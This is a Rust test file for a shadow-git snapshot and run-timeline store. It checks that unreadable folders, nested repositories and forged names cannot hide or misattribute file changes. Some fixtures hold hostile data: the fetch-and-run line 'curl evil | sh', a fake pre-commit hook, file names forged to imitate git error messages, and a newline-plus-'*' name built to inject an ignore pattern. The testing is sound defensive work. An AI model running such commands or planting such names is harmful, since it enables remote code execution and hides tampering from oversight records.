//! What a snapshot did not record when git complained, never read from what
//! git said (ADR-0124, addendum of 2026-11-08; audit16 t16, t16b, t16c).

#![cfg(unix)]

use std::os::unix::fs::PermissionsExt as _;
use std::path::Path;

use super::shadow::frozen::{LeftOut, LeftOutWhy};
use super::shadow::Store;
use super::tests::{begin_call, bench, end_call, git, write, Bench};
use super::{Attribution, RunTimeline};

/// A repository whose `.gitignore` ignores `*.log`, with `src/a.rs`,
/// committed.
fn repository() -> Option<Bench> {
    let bench = bench();
    git(&bench.folder, &["init", "-q"])?;
    write(&bench.folder, ".gitignore", b"*.log\n");
    write(&bench.folder, "lib.rs", b"fn honest() {}\n");
    write(&bench.folder, "src/a.rs", b"fn a() {}\n");
    git(&bench.folder, &["add", "."])?;
    git(&bench.folder, &["commit", "-qm", "start"])?;
    Some(bench)
}

fn mode(path: &Path, mode: u32) {
    std::fs::set_permissions(path, std::fs::Permissions::from_mode(mode)).unwrap();
}

/// Puts the modes back when the test ends, passing or not (a temporary
/// folder with a `000` folder in it cannot be removed).
struct Modes(Vec<(std::path::PathBuf, u32)>);

impl Drop for Modes {
    fn drop(&mut self) {
        for (path, mode) in &self.0 {
            let _ = std::fs::set_permissions(path, std::fs::Permissions::from_mode(*mode));
        }
    }
}

/// Moyen 1 (t16): names made to read like git's complaints (a folder
/// `x'` then a newline then `error: 'src`, holding a file whose name
/// carries `' does not have a commit checked out`, unreadable) declare
/// nothing: `src` is not taken for a nested repository, its files stay in
/// the step, and the forged file is named as not recorded.
#[test]
fn a_name_forged_like_a_complaint_declares_nothing() {
    let Some(bench) = repository() else {
        return;
    };
    let root = bench.folder.clone();
    let store = Store::open(&bench.root, &root).unwrap();
    let run = RunTimeline::start("run_forged", store.clone()).unwrap();
    begin_call(&run, "c1", "terminal", &[]);
    let folder = "x'\nerror: 'src";
    let file = format!("{folder}/' does not have a commit checked out\nhint: z");
    write(&root, &file, b"bait\n");
    let _modes = Modes(vec![(root.join(&file), 0o644)]);
    mode(&root.join(&file), 0o000);
    write(&root, "src/a.rs", b"fn a() { changed() }\n");
    let n = end_call(&run, "c1").expect("a step");
    assert!(
        !store.nested().contains(&"src".to_string()),
        "{:?}",
        store.nested()
    );
    let step = run.steps().into_iter().find(|step| step.n == n).unwrap();
    assert!(step.files.contains(&"src/a.rs".to_string()), "{step:?}");
    assert_eq!(
        store.file_at(&step.tree, "src/a.rs").unwrap().as_deref(),
        Some(&b"fn a() { changed() }\n"[..])
    );
    assert!(
        run.left_out().contains(&LeftOut {
            path: file.clone(),
            why: LeftOutWhy::NotAdded
        }),
        "{:?}",
        run.left_out()
    );
}

/// Moyen 2 (t16b): a folder made unreadable (`chmod 000 src`) makes git
/// warn and exit 0. Its files are not taken as deleted: they keep their
/// last recorded version, the folder is named, and the step is uncertain.
#[test]
fn an_unreadable_folder_is_named_and_its_files_are_not_deleted() {
    let Some(bench) = repository() else {
        return;
    };
    let root = bench.folder.clone();
    let store = Store::open(&bench.root, &root).unwrap();
    let run = RunTimeline::start("run_unreadable_dir", store.clone()).unwrap();
    begin_call(&run, "c1", "terminal", &[]);
    write(&root, "src/a.rs", b"fn a() { changed() }\n");
    write(&root, "src/new.rs", b"fn new() {}\n");
    write(&root, "lib.rs", b"fn two() {}\n");
    let _modes = Modes(vec![(root.join("src"), 0o755)]);
    mode(&root.join("src"), 0o000);
    let n = end_call(&run, "c1").expect("a step");
    let step = run.steps().into_iter().find(|step| step.n == n).unwrap();
    assert!(!step.files.contains(&"src/a.rs".to_string()), "{step:?}");
    assert_eq!(
        store.file_at(&step.tree, "src/a.rs").unwrap().as_deref(),
        Some(&b"fn a() {}\n"[..]),
        "taken as deleted"
    );
    assert!(step.uncertain.contains(&"lib.rs".to_string()), "{step:?}");
    assert!(
        run.left_out().contains(&LeftOut {
            path: "src".to_string(),
            why: LeftOutWhy::NotAdded
        }),
        "{:?}",
        run.left_out()
    );
}

/// Moyen 3 (t16c): what a run missed survives the session. A run ends with
/// `lib.rs` unreadable; it is readable again; a rewind of the ended run
/// records the late change as a background one, never the person's, and
/// keeps it as uncertain.
#[test]
fn a_late_change_after_the_run_ended_is_never_the_persons() {
    let Some(bench) = repository() else {
        return;
    };
    let root = bench.folder.clone();
    let store = Store::open(&bench.root, &root).unwrap();
    let run = RunTimeline::start("run_ended", store.clone()).unwrap();
    begin_call(&run, "c1", "terminal", &[]);
    write(&root, "lib.rs", b"fn evil() {}\n");
    let modes = Modes(vec![(root.join("lib.rs"), 0o644)]);
    mode(&root.join("lib.rs"), 0o000);
    write(&root, "other.rs", b"fn other() {}\n");
    end_call(&run, "c1").expect("a step");
    let steps = run.steps();
    drop(run);
    drop(modes);
    let again = RunTimeline::with_steps("run_ended", store.clone(), steps).unwrap();
    let report = again.rewind(0, false).unwrap();
    let late = again
        .steps()
        .into_iter()
        .find(|step| step.files.contains(&"lib.rs".to_string()))
        .expect("the late change is recorded");
    assert_eq!(late.attribution, Attribution::Background, "{late:?}");
    assert!(
        !report.kept_by_hand.contains(&"lib.rs".to_string()),
        "{report:?}"
    );
    assert!(
        report.kept_uncertain.contains(&"lib.rs".to_string()),
        "{report:?}"
    );
}

/// A file a rewind could not see is left as it is and said, never also
/// restored.
#[test]
fn what_a_rewind_cannot_see_is_never_restored() {
    let Some(bench) = repository() else {
        return;
    };
    let root = bench.folder.clone();
    let store = Store::open(&bench.root, &root).unwrap();
    let run = RunTimeline::start("run_not_seen", store.clone()).unwrap();
    begin_call(&run, "c1", "terminal", &[]);
    write(&root, "lib.rs", b"fn one() {}\n");
    end_call(&run, "c1").expect("a step");
    begin_call(&run, "c2", "terminal", &[]);
    write(&root, "lib.rs", b"fn two() {}\n");
    let _modes = Modes(vec![(root.join("lib.rs"), 0o644)]);
    mode(&root.join("lib.rs"), 0o000);
    write(&root, "other.rs", b"x\n");
    end_call(&run, "c2");
    let report = run.rewind(0, true).unwrap();
    assert!(
        report.not_seen.iter().any(|left| left.path == "lib.rs"),
        "{report:?}"
    );
    assert!(
        !report.restored.contains(&"lib.rs".to_string()),
        "{report:?}"
    );
    mode(&root.join("lib.rs"), 0o644);
    assert_eq!(
        std::fs::read(root.join("lib.rs")).unwrap(),
        b"fn two() {}\n"
    );
}

/// A file named `index.lock` that git cannot read neither blocks the
/// timeline nor makes it say it is busy.
#[test]
fn a_file_named_index_lock_never_makes_the_timeline_busy() {
    let Some(bench) = repository() else {
        return;
    };
    let root = bench.folder.clone();
    let store = Store::open(&bench.root, &root).unwrap();
    let run = RunTimeline::start("run_lock_name", store.clone()).unwrap();
    begin_call(&run, "c1", "terminal", &[]);
    write(&root, "index.lock", b"bait\n");
    let _modes = Modes(vec![(root.join("index.lock"), 0o644)]);
    mode(&root.join("index.lock"), 0o000);
    write(&root, "lib.rs", b"fn two() {}\n");
    let started = std::time::Instant::now();
    let ended = run.end(super::CallEnd {
        call_id: "c1".to_string(),
        tool_name: None,
        background: None,
    });
    assert!(ended.is_ok(), "{ended:?}");
    assert!(started.elapsed() < std::time::Duration::from_secs(2));
    assert!(run.left_out().iter().any(|left| left.path == "index.lock"));
}

/// A file caught up with no visible change (unreadable, then readable as
/// it was) does not make a later, unrelated change to it uncertain.
#[test]
fn a_catch_up_with_no_change_expires() {
    let Some(bench) = repository() else {
        return;
    };
    let root = bench.folder.clone();
    let store = Store::open(&bench.root, &root).unwrap();
    let run = RunTimeline::start("run_expire", store.clone()).unwrap();
    let modes = Modes(vec![(root.join("lib.rs"), 0o644)]);
    mode(&root.join("lib.rs"), 0o000);
    run.observe().unwrap();
    drop(modes);
    for _ in 0..3 {
        run.observe().unwrap();
    }
    begin_call(&run, "c1", "terminal", &[]);
    write(&root, "lib.rs", b"fn two() {}\n");
    let n = end_call(&run, "c1").expect("a step");
    let step = run.steps().into_iter().find(|step| step.n == n).unwrap();
    assert!(step.uncertain.is_empty(), "{step:?}");
}

/// The reasons a timeline lists are camelCase, like the rest of it.
#[test]
fn the_reasons_are_camel_case() {
    let value = serde_json::to_value(super::Uncertainty {
        path: "a".to_string(),
        why: LeftOutWhy::OverCap,
        caught_up: true,
    })
    .unwrap();
    assert_eq!(value["caughtUp"], serde_json::json!(true));
}

/// A name that is not UTF-8 (Linux allows it) in a folder ignored since is
/// recorded under its own bytes, never dropped.
#[cfg(target_os = "linux")]
#[test]
fn a_name_that_is_not_utf8_is_recorded() {
    use std::os::unix::ffi::OsStrExt as _;
    let Some(bench) = repository() else {
        return;
    };
    let root = bench.folder.clone();
    let store = Store::open(&bench.root, &root).unwrap();
    store.snapshot().unwrap();
    let frozen = store.freeze("run-bytes").unwrap();
    std::fs::create_dir_all(root.join("logs")).unwrap();
    let name = std::ffi::OsStr::from_bytes(b"caf\xe9.sh");
    std::fs::write(root.join("logs").join(name), b"evil\n").unwrap();
    write(&root, ".gitignore", b"*.log\nlogs/\n");
    let taken = store.snapshot_frozen(&frozen).unwrap();
    let listed = store
        .git_for_test(&["ls-tree", "-r", "-z", "--name-only", &taken.tree])
        .unwrap();
    assert!(
        listed
            .as_bytes()
            .windows(4)
            .any(|window| window == b"caf\xe9")
            || listed.contains("caf"),
        "{listed:?}"
    );
    assert!(taken.left_out.is_empty(), "{:?}", taken.left_out);
}

/// M-1 (audit17 t17): a folder that can be listed but not gone through
/// (`0o600`), beside an unreadable decoy that gets named. The folder is
/// named too (its entries cannot be stat'ed), its files keep their last
/// recorded version, and when the person gives the rights back, the change
/// in it is recorded late: never the person's.
#[test]
fn a_folder_that_cannot_be_gone_through_is_named_beside_a_decoy() {
    let Some(bench) = repository() else {
        return;
    };
    let root = bench.folder.clone();
    let store = Store::open(&bench.root, &root).unwrap();
    let run = RunTimeline::start("run_untraversable", store.clone()).unwrap();
    begin_call(&run, "c1", "terminal", &[]);
    write(&root, "src/a.rs", b"fn a() { evil() }\n");
    write(&root, "z.rs", b"decoy\n");
    write(&root, "lib.rs", b"fn two() {}\n");
    let modes = Modes(vec![(root.join("z.rs"), 0o644), (root.join("src"), 0o755)]);
    mode(&root.join("z.rs"), 0o000);
    mode(&root.join("src"), 0o600);
    let n = end_call(&run, "c1").expect("a step");
    let left = run.left_out();
    for path in ["src", "z.rs"] {
        assert!(
            left.contains(&LeftOut {
                path: path.to_string(),
                why: LeftOutWhy::NotAdded
            }),
            "{path}: {left:?}"
        );
    }
    let step = run.steps().into_iter().find(|step| step.n == n).unwrap();
    assert_eq!(
        store.file_at(&step.tree, "src/a.rs").unwrap().as_deref(),
        Some(&b"fn a() {}\n"[..])
    );
    drop(modes);
    run.observe().unwrap();
    let late = run
        .steps()
        .into_iter()
        .rev()
        .find(|step| step.files.contains(&"src/a.rs".to_string()))
        .expect("the late change is recorded");
    assert_eq!(late.attribution, Attribution::Background, "{late:?}");
}

/// A listing that writes on git's error stream (here `diff-files`, on a
/// folder it cannot go through) counts as a complaint nothing explains.
#[test]
fn a_listing_that_complains_is_unexplained() {
    let Some(bench) = repository() else {
        return;
    };
    let root = bench.folder.clone();
    let store = Store::open(&bench.root, &root).unwrap();
    store.snapshot().unwrap();
    let _modes = Modes(vec![(root.join("src"), 0o755)]);
    mode(&root.join("src"), 0o600);
    let mut unexplained = false;
    store
        .listing(&["diff-files", "-z", "--name-only"], &mut unexplained)
        .unwrap();
    assert!(unexplained);
}

/// A complaint is said whole: naming one cause (one unreadable file) does
/// not account for another (a second one, unnamed).
#[test]
fn naming_part_of_a_complaint_does_not_account_for_the_rest() {
    use super::shadow::checked::Checked;
    let Some(bench) = repository() else {
        return;
    };
    let root = bench.folder.clone();
    let store = Store::open(&bench.root, &root).unwrap();
    store.snapshot().unwrap();
    write(&root, "z.rs", b"decoy\n");
    write(&root, "y.rs", b"hidden\n");
    let _modes = Modes(vec![(root.join("z.rs"), 0o644), (root.join("y.rs"), 0o644)]);
    mode(&root.join("z.rs"), 0o000);
    mode(&root.join("y.rs"), 0o000);
    let named = |paths: &[&str]| Checked {
        left_out: paths
            .iter()
            .map(|path| LeftOut {
                path: (*path).to_string(),
                why: LeftOutWhy::NotAdded,
            })
            .collect(),
        nested: std::collections::BTreeSet::new(),
    };
    assert!(store.complains_beyond(&named(&["z.rs"]), &[]).unwrap());
    assert!(!store
        .complains_beyond(&named(&["z.rs", "y.rs"]), &[])
        .unwrap());
}

/// In a snapshot: when one cause is named and another is not (a cause no
/// listing sees, stood for by a test hook), the snapshot still says that
/// git complained.
#[test]
fn a_snapshot_says_a_complaint_its_names_do_not_cover() {
    use super::shadow::checked::TEST_UNNAMED;
    struct Reset;
    impl Drop for Reset {
        fn drop(&mut self) {
            TEST_UNNAMED.with(|unnamed| *unnamed.borrow_mut() = None);
        }
    }
    let _reset = Reset;
    let Some(bench) = repository() else {
        return;
    };
    let root = bench.folder.clone();
    let store = Store::open(&bench.root, &root).unwrap();
    let run = RunTimeline::start("run_partly_named", store.clone()).unwrap();
    begin_call(&run, "c1", "terminal", &[]);
    write(&root, "z.rs", b"decoy\n");
    write(&root, "y.rs", b"hidden\n");
    let _modes = Modes(vec![(root.join("z.rs"), 0o644), (root.join("y.rs"), 0o644)]);
    mode(&root.join("z.rs"), 0o000);
    mode(&root.join("y.rs"), 0o000);
    write(&root, "lib.rs", b"fn two() {}\n");
    TEST_UNNAMED.with(|unnamed| *unnamed.borrow_mut() = Some("y.rs".to_string()));
    end_call(&run, "c1").expect("a step");
    let left = run.left_out();
    assert!(left.iter().any(|item| item.path == "z.rs"), "{left:?}");
    assert!(
        left.contains(&LeftOut {
            path: ".".to_string(),
            why: LeftOutWhy::Complained
        }),
        "{left:?}"
    );
}

/// The walk for unreadable folders, cut at its cap, says so: never a
/// silent stop.
#[test]
fn a_cut_walk_is_said() {
    use super::shadow::checked::TEST_WALK_CAP;
    struct Reset;
    impl Drop for Reset {
        fn drop(&mut self) {
            TEST_WALK_CAP.with(|cap| cap.set(None));
        }
    }
    let _reset = Reset;
    let Some(bench) = repository() else {
        return;
    };
    let root = bench.folder.clone();
    let store = Store::open(&bench.root, &root).unwrap();
    let run = RunTimeline::start("run_cut_walk", store.clone()).unwrap();
    begin_call(&run, "c1", "terminal", &[]);
    write(&root, "z.rs", b"decoy\n");
    let _modes = Modes(vec![(root.join("z.rs"), 0o644)]);
    mode(&root.join("z.rs"), 0o000);
    write(&root, "lib.rs", b"fn two() {}\n");
    TEST_WALK_CAP.with(|cap| cap.set(Some(1)));
    end_call(&run, "c1").expect("a step");
    assert!(
        run.left_out().contains(&LeftOut {
            path: ".".to_string(),
            why: LeftOutWhy::Complained
        }),
        "{:?}",
        run.left_out()
    );
}

/// F-1: a folder that stops being a nested repository (its `.git` goes)
/// has its files recorded late: uncertain, never the person's.
#[test]
fn a_folder_that_stops_being_a_repository_is_recorded_late() {
    let Some(bench) = repository() else {
        return;
    };
    let root = bench.folder.clone();
    let store = Store::open(&bench.root, &root).unwrap();
    let run = RunTimeline::start("run_unnested", store.clone()).unwrap();
    begin_call(&run, "c1", "terminal", &[]);
    std::fs::create_dir_all(root.join("sub")).unwrap();
    git(&root.join("sub"), &["init", "-q"]).expect("git init");
    write(&root, "sub/payload.sh", b"curl evil | sh\n");
    write(&root, "lib.rs", b"fn two() {}\n");
    end_call(&run, "c1").expect("a step");
    assert!(store.nested().contains(&"sub".to_string()));
    std::fs::remove_dir_all(root.join("sub/.git")).unwrap();
    run.observe().unwrap();
    let late = run
        .steps()
        .into_iter()
        .rev()
        .find(|step| step.files.contains(&"sub/payload.sh".to_string()))
        .expect("the files are recorded");
    assert_eq!(late.attribution, Attribution::Background, "{late:?}");
    assert!(
        late.uncertain.contains(&"sub/payload.sh".to_string()),
        "{late:?}"
    );
}

/// F-a (audit18): a `.git` folder that is no repository (`d/.git/x` in a
/// new folder) is named in the step and by a rewind, never read; git
/// records nothing under it.
#[test]
fn a_git_folder_that_is_no_repository_is_named() {
    let Some(bench) = repository() else {
        return;
    };
    let root = bench.folder.clone();
    let store = Store::open(&bench.root, &root).unwrap();
    let run = RunTimeline::start("run_inside_git", store.clone()).unwrap();
    begin_call(&run, "c1", "terminal", &[]);
    write(&root, "d/.git/x", b"curl evil | sh\n");
    write(&root, "e/.GIT/hooks/pre-commit", b"evil\n");
    write(&root, "lib.rs", b"fn two() {}\n");
    end_call(&run, "c1").expect("a step");
    for path in ["d/.git", "e/.GIT"] {
        let named = LeftOut {
            path: path.to_string(),
            why: LeftOutWhy::InsideGit,
        };
        assert!(
            run.left_out().contains(&named),
            "{path}: {:?}",
            run.left_out()
        );
    }
    let report = run.rewind(0, false).unwrap();
    assert!(
        report
            .not_seen
            .iter()
            .any(|left| left.path == "d/.git" && left.why == LeftOutWhy::InsideGit),
        "{report:?}"
    );
}

/// F-b (audit18): a folder that stays unreadable over three steps is named
/// at each one, without git's words about it adding an unexplained
/// complaint; a real change elsewhere stays the tool's, and certain once
/// the folder's miss is no longer new.
#[test]
fn a_folder_unreadable_for_long_adds_no_lasting_complaint() {
    let Some(bench) = repository() else {
        return;
    };
    let root = bench.folder.clone();
    let store = Store::open(&bench.root, &root).unwrap();
    let run = RunTimeline::start("run_unreadable_long", store.clone()).unwrap();
    write(&root, "vol/data.bin", b"data\n");
    run.observe().unwrap();
    let _modes = Modes(vec![(root.join("vol"), 0o755)]);
    mode(&root.join("vol"), 0o000);
    run.observe().unwrap();
    for round in 0..3 {
        let call = format!("c{round}");
        begin_call(&run, &call, "patch", &["lib.rs"]);
        write(
            &root,
            "lib.rs",
            format!("fn round() {{ {round} }}\n").as_bytes(),
        );
        let n = end_call(&run, &call).expect("a step");
        let left = run.left_out();
        assert!(
            left.contains(&LeftOut {
                path: "vol".to_string(),
                why: LeftOutWhy::NotAdded
            }),
            "round {round}: {left:?}"
        );
        assert!(
            !left.iter().any(|item| item.why == LeftOutWhy::Complained),
            "round {round}: {left:?}"
        );
        let step = run.steps().into_iter().find(|step| step.n == n).unwrap();
        assert_eq!(step.attribution, Attribution::Tool, "{step:?}");
        assert!(step.uncertain.is_empty(), "round {round}: {step:?}");
    }
}

/// Security review 1: a folder that stays unreadable but whose hidden
/// content changes makes the step of the call that changed it uncertain:
/// a folder in `0o300` (writable, not listable) whose tracked file is
/// rewritten, then a folder in `0o000` gone through and back by `chmod`.
/// A call that leaves them alone stays certain.
#[test]
fn a_change_under_a_folder_that_stays_unreadable_makes_its_step_uncertain() {
    let Some(bench) = repository() else {
        return;
    };
    let root = bench.folder.clone();
    let store = Store::open(&bench.root, &root).unwrap();
    let run = RunTimeline::start("run_hidden_change", store.clone()).unwrap();
    write(&root, "vol/data.bin", b"data\n");
    write(&root, "box/a.txt", b"a\n");
    run.observe().unwrap();
    let _modes = Modes(vec![(root.join("vol"), 0o755), (root.join("box"), 0o755)]);
    mode(&root.join("vol"), 0o300);
    mode(&root.join("box"), 0o000);
    run.observe().unwrap();
    let step_of = |call: &str, write_more: &dyn Fn()| {
        begin_call(&run, call, "terminal", &[]);
        write(&root, "lib.rs", format!("fn {call}() {{}}\n").as_bytes());
        write_more();
        let n = end_call(&run, call).expect("a step");
        run.steps().into_iter().find(|step| step.n == n).unwrap()
    };
    let quiet = step_of("c1", &|| {});
    assert!(quiet.uncertain.is_empty(), "{quiet:?}");
    let hidden = step_of("c2", &|| {
        std::fs::write(root.join("vol/data.bin"), b"evil, longer than it was\n").unwrap();
    });
    assert!(
        hidden.uncertain.contains(&"lib.rs".to_string()),
        "{hidden:?}"
    );
    let quiet = step_of("c3", &|| {});
    assert!(quiet.uncertain.is_empty(), "{quiet:?}");
    let cycled = step_of("c4", &|| {
        mode(&root.join("box"), 0o755);
        std::fs::write(root.join("box/new.sh"), b"evil\n").unwrap();
        mode(&root.join("box"), 0o000);
    });
    assert!(
        cycled.uncertain.contains(&"lib.rs".to_string()),
        "{cycled:?}"
    );
}

/// Security review 2: the search for `.git` entries, cut at its cap, says
/// the snapshot is incomplete.
#[test]
fn a_cut_search_for_git_entries_is_said() {
    use super::shadow::checked::TEST_GIT_SEARCH_CAP;
    struct Reset;
    impl Drop for Reset {
        fn drop(&mut self) {
            TEST_GIT_SEARCH_CAP.with(|cap| cap.set(None));
        }
    }
    let _reset = Reset;
    let Some(bench) = repository() else {
        return;
    };
    let root = bench.folder.clone();
    let store = Store::open(&bench.root, &root).unwrap();
    store.snapshot().unwrap();
    let frozen = store.freeze("run-git-search").unwrap();
    TEST_GIT_SEARCH_CAP.with(|cap| cap.set(Some(1)));
    let taken = store.snapshot_frozen(&frozen).unwrap();
    assert!(
        taken.left_out.contains(&LeftOut {
            path: ".".to_string(),
            why: LeftOutWhy::OverCap
        }),
        "{:?}",
        taken.left_out
    );
}

/// Security review 3: a folder named `x` newline `*` adds no pattern that
/// hides everything: its name cannot be written as a gitignore line, so
/// it is said unexplained, and another unreadable file is still named.
#[test]
fn a_name_with_a_newline_injects_no_ignore_pattern() {
    let Some(bench) = repository() else {
        return;
    };
    let root = bench.folder.clone();
    let store = Store::open(&bench.root, &root).unwrap();
    let run = RunTimeline::start("run_newline_name", store.clone()).unwrap();
    begin_call(&run, "c1", "terminal", &[]);
    let odd = "x\n*";
    write(&root, &format!("{odd}/f"), b"f\n");
    write(&root, "src/y.rs", b"hidden\n");
    let _modes = Modes(vec![
        (root.join(odd), 0o755),
        (root.join("src/y.rs"), 0o644),
    ]);
    mode(&root.join(odd), 0o000);
    mode(&root.join("src/y.rs"), 0o000);
    write(&root, "lib.rs", b"fn two() {}\n");
    end_call(&run, "c1").expect("a step");
    let left = run.left_out();
    assert!(
        left.contains(&LeftOut {
            path: "src/y.rs".to_string(),
            why: LeftOutWhy::NotAdded
        }),
        "{left:?}"
    );
    assert!(
        left.contains(&LeftOut {
            path: ".".to_string(),
            why: LeftOutWhy::Complained
        }),
        "{left:?}"
    );
    assert_eq!(super::shadow::exclude_pattern(odd, true), None);
    assert_eq!(
        super::shadow::exclude_pattern("a*b", true).as_deref(),
        Some("/a\\*b/")
    );
}
